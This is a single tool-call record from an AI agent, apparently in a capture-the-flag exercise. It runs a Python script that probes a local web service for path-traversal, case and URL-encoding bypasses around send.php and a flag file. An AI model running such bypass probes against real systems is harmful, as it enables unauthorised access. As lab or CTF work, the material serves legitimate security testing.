# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'PY'\nimport http.client\n# send.php 全路径覆盖变体：路径遍历/大小写/编码绕过（可能目录限制）\ndef get(p):\n    c=http.client.HTTPConnection('127.0.0.1',32867,timeout=10)\n    c.request('GET',p)\n    r=c.getresponse(); b=r.read(); c.close()\n    return r.status, len(b)\npaths=['//send.php','/./send.php','/send.php/','/send.php?x=1','/SEND.PHP','/Send.php','/%73end.php','/send%2ephp','//images/flag','/images//flag.txt','/images/../send.php']\nfor p in paths:\n    s,l=get(p)\n    if s not in (404,):\n        print('HIT', p, s, l)\nprint('done')\nPY"},"identifier":"path_bypass_probe"}
```

